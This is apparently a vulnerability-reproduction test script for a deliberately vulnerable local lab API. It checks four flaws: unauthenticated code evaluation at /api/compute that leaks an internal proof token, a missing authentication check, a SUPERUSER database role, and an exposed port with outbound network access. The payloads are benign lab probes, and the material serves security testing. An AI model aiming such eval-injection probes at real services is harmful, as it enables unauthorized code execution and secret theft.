#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21820}"
DIRECT_PORT="${LAB_DIRECT_PORT:-21821}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

PROOF="lab-internal-proof-token-demo"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-api-exec-lab" and d.get("records")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-api-exec-lab (vulnerable-main) did not become ready on ${BASE_URL}" >&2
  exit 1
fi

echo "=== [1] Layer code_exec: unauthenticated external input is evaluated as code (CWE-94) ==="
# 認証ヘッダを付けずに、内部シークレットを参照する式を送り込む
curl -fsS -m 5 -X POST "${BASE_URL}/api/compute" \
  -H "Content-Type: application/json" \
  -d "{\"expr\": \"_INTERNAL_PROOF\"}" > "$TMP_DIR/rce_proof.json"
curl -fsS -m 5 -X POST "${BASE_URL}/api/compute" \
  -H "Content-Type: application/json" \
  -d "{\"expr\": \"6*7\"}" > "$TMP_DIR/rce_calc.json"

python3 - "$TMP_DIR/rce_proof.json" "$TMP_DIR/rce_calc.json" "$PROOF" <<'PY'
import json, pathlib, sys
proof_obj = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
calc_obj = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
proof = sys.argv[3]
if not (proof_obj.get("ok") is True and proof_obj.get("result") == proof):
    sys.exit(f"FAIL: expected eval to leak internal proof, got {proof_obj}")
if not (calc_obj.get("ok") is True and calc_obj.get("result") == "42"):
    sys.exit(f"FAIL: expected eval of '6*7' to compute 42, got {calc_obj}")
print("REPRODUCED code_exec: unauthenticated POST /api/compute evaluated arbitrary code and leaked the internal proof.")
PY

echo "=== [2] Layer preauth: dangerous endpoint reachable with no authentication ==="
code="$(curl -s -o "$TMP_DIR/noauth.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/compute" \
  -H "Content-Type: application/json" -d "{\"expr\": \"1+1\"}")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected unauthenticated POST /api/compute to return 200 on vulnerable main, got ${code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/noauth.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if not (d.get("ok") is True and d.get("result") == "2"):
    sys.exit(f"FAIL: expected unauthenticated compute to succeed, got {d}")
print("REPRODUCED preauth: POST /api/compute executed with no Authorization header.")
PY

echo "=== [3] Layer db_priv: app DB role is SUPERUSER and can read the all-DB connection registry ==="
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "${is_super}" != "True" ]]; then
  echo "FAIL: expected portal_app to be SUPERUSER on vulnerable main, got ${is_super}" >&2
  exit 1
fi
reg_count="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT count(*) FROM db_connection_registry").fetchone()[0])')"
if [[ "${reg_count}" != "2" ]]; then
  echo "FAIL: expected app role to read db_connection_registry on vulnerable main, got ${reg_count}" >&2
  exit 1
fi
echo "REPRODUCED db_priv: portal_app is SUPERUSER and read ${reg_count} rows from db_connection_registry."

echo "=== [4] Layer netseg: backend direct port exposed and api container can egress ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-api-exec-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve the api on vulnerable main" >&2
  exit 1
fi
PROJECT="$(docker compose config --format json | python3 -c 'import json,sys; print(json.load(sys.stdin)["name"])')"
api_cid="$(docker container ls -q --no-trunc \
  --filter "label=com.docker.compose.project=${PROJECT}" \
  --filter "label=com.docker.compose.service=api" | head -n 1)"
if [[ -z "$api_cid" ]]; then
  echo "FAIL: api container not found for project ${PROJECT}" >&2
  exit 1
fi
external_net="$(python3 - "$api_cid" <<'PY'
import json, subprocess, sys
cid = sys.argv[1]
nets = json.loads(subprocess.check_output(["docker", "inspect", "-f", "{{json .NetworkSettings.Networks}}", cid], text=True))
ext = []
for name in nets:
    internal = subprocess.check_output(["docker", "network", "inspect", "-f", "{{.Internal}}", name], text=True).strip()
    if internal != "true":
        ext.append(name)
print(",".join(ext))
PY
)"
if [[ -z "${external_net}" ]]; then
  echo "FAIL: expected api container to be attached to an egress-capable (non-internal) network on vulnerable main" >&2
  exit 1
fi
echo "REPRODUCED netseg: direct port ${DIRECT_PORT} is open and api is on non-internal network(s): ${external_net}."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
